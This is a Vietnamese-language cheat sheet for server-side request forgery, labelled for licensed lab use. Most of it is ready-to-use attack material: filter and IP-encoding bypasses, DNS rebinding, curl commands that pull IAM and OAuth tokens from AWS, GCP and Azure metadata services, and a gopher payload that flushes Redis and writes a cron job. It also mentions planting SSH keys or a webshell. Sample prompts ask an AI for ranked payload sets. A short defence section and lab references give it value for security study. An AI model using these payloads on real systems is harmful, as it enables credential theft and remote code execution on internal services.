# 24 - Cheatsheet SSRF (lab / được cấp phép)

SSRF = server tự gửi request thay mình. Mục tiêu: chứng minh server chạm được host nội bộ / metadata cloud, rồi leo từ đọc sang ghi (Redis, Docker socket, K8s, cloud credentials).

## 1. Dấu hiệu và điểm chèn

- Tham số URL/path/host: `url=`, `uri=`, `next=`, `dest=`, `redirect=`, `image=`, `feed=`, `webhook=`, `callback=`, `proxy=`, `fetch=`, `link=`, `src=`.
- Chức năng: import ảnh/tệp từ URL, webhook test, PDF/HTML render, avatar fetch, RSS reader, URL preview, SSO metadata/JWKS fetch, open-graph scraper.
- Header có thể bị dùng: `Host`, `X-Forwarded-Host`, `X-Forwarded-For`, `Referer`, `Origin`, `X-Original-URL`.
- Thử ngay: `http://127.0.0.1:80`, `http://localhost`, `http://[::1]`, `http://169.254.169.254/latest/meta-data/`. Phân biệt lỗi "connection refused" (chạm được nhưng cổng đóng) với "invalid url"/timeout (bị lọc).

## 2. Bypass IP / filter

| Filter | Payload thử |
|---|---|
| Chặn `127.0.0.1` dạng chuỗi | `http://127.1/`, `http://2130706433/`, `http://0x7f000001/`, `http://017700000001/`, `http://[::ffff:127.0.0.1]/`, `http://0/` |
| Chặn `localhost` | `http://localtest.me/`, `http://127.0.0.1.nip.io/`, `http://spoofed.burpcollaborator.net` (DNS rebinding) |
| Chỉ cho http(s) | thử `gopher://`, `dict://`, `file://`, `ftp://`, `ldap://`, `jar:`, `netdoc:`; nếu bị chuẩn hoá, nhồi `http://x@127.0.0.1/` |
| Chặn theo path | `http://127.0.0.1:6379/%0d%0a`, `http://127.0.0.1:80/#@evil.com`, `http://evil.com@127.0.0.1/` |
| Chặn redirect | Dựng server mình trả `302 Location: http://169.254.169.254/...`; thử 301/302/303/307/308 qua nhiều vòng |
| SSRF only http(s) + host allowlist | DNS rebinding: domain trả A `1.2.3.4` lần 1, `127.0.0.1` lần 2, TTL 0 |

## 3. Cloud metadata

```bash
# AWS IMDSv1
curl -s http://169.254.169.254/latest/meta-data/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
# AWS IMDSv2 (cần PUT lấy token; SSRF thường khó hơn nhưng thử)
curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
curl -s http://169.254.169.254/latest/meta-data/ -H 'X-aws-ec2-metadata-token: <TOKEN>'
# GCP (cần header Metadata-Flavor: Google)
curl -s http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token -H 'Metadata-Flavor: Google'
# Azure
curl -s 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -H 'Metadata: true'
# DigitalOcean / Alibaba / Oracle (lab)
curl -s http://169.254.169.254/metadata/v1/ ; curl -s http://100.100.100.200/latest/meta-data/
```

- Header bắt buộc như `Metadata-Flavor` / `Metadata: true`: tìm điểm chèn header (`X-Forwarded-*`, endpoint proxy) hoặc protocol smuggling.
- ECS task metadata: `http://169.254.170.2/v2/credentials/<id>`; EKS Pod Identity: `http://169.254.170.23/v1/credentials`.

## 4. Giao thức không phải HTTP

```text
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$30%0d%0a<CRON_PAYLOAD>%0d%0a
dict://127.0.0.1:6379/info
file:///etc/passwd
http://127.0.0.1:2375/containers/json        # Docker daemon
http://127.0.0.1:10255/pods                  # kubelet read-only
http://127.0.0.1:8500/v1/catalog/services    # Consul
http://127.0.0.1:9000/                      # MinIO / internal admin
```

- Redis qua gopher: ghi cron `/var/spool/cron/crontabs/root`, SSH `authorized_keys`, webshell vào webroot. Với Redis 6+ ACL dùng `AUTH` trước.
- Ghi đè DNS hoặc cấu hình nội bộ chỉ làm trong lab được cấp phép; luôn dọn sau khi test.

## 5. Blind SSRF

- Dùng OAST: `interactsh-client`, Burp Collaborator, webhook.site — dán domain vào tham số, chờ DNS/HTTP callback, xem User-Agent để biết lib nào gửi.
- Phân biệt DNS-only vs HTTP: đổi scheme `http`, `https`, `ftp`; xem port trong callback.
- Nếu chỉ DNS ra ngoài: thử redirect tới IP nội bộ trong Location, hoặc DNS rebinding.
- Thời gian phản hồi là kênh blind: `127.0.0.1:22` mở → nhanh; cổng đóng → nhanh lỗi; filtered → timeout.

## 6. Tools và lab

```bash
# lab local
docker run -d -p 6379:6379 redis:7
python3 -m http.server 8000
# OAST
interactsh-client -v
# quét
nuclei -u https://target.example -tags ssrf -rate-limit 10
# kiểm tra redirect / gopher
curl -v 'https://target.example/fetch?url=http://127.1:6379/'
```

- Lab hợp pháp: PortSwigger Web Security Academy SSRF, TryHackMe SSRF, HackTheBox (SSRF boxes), `vulhub` ssrf cases.

## 7. Phòng thủ

- Allowlist scheme + host sau khi resolve DNS; chặn IP private/link-local/loopback sau khi resolve lần cuối (chống DNS rebinding bằng resolve một lần rồi pin IP).
- Tắt redirect tự động hoặc kiểm tra lại từng hop; giới hạn port trong allowlist (80/443).
- Cloud: bắt buộc IMDSv2 (`HttpTokens=required`), hop limit = 1; không gắn role quá rộng cho EC2/ECS task.
- Tách network egress cho service fetch; metadata endpoint chỉ cho workload cần.
- Log URL người dùng nhập, cảnh báo khi resolve ra `127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254/16`, `::1`, `fc00::/7`.

## 8. Prompt mẫu

- "Endpoint `/api/import?url=` gọi `requests.get(url)` với timeout 5s. Viết bộ 12 payload SSRF test thứ tự ưu tiên: localhost, metadata AWS/GCP/Azure, bypass IP encoding, gopher tới Redis. Kèm cách xác nhận từ response."
- "Chỉ có blind SSRF (DNS callback). Viết quy trình phân biệt DNS-only với HTTP, cách thử redirect nội bộ và DNS rebinding, kèm lệnh interactsh-client."
- "Rà soát code Node.js fetch URL người dùng. Liệt kê 6 lỗi SSRF điển hình và patch tối thiểu cho từng lỗi."
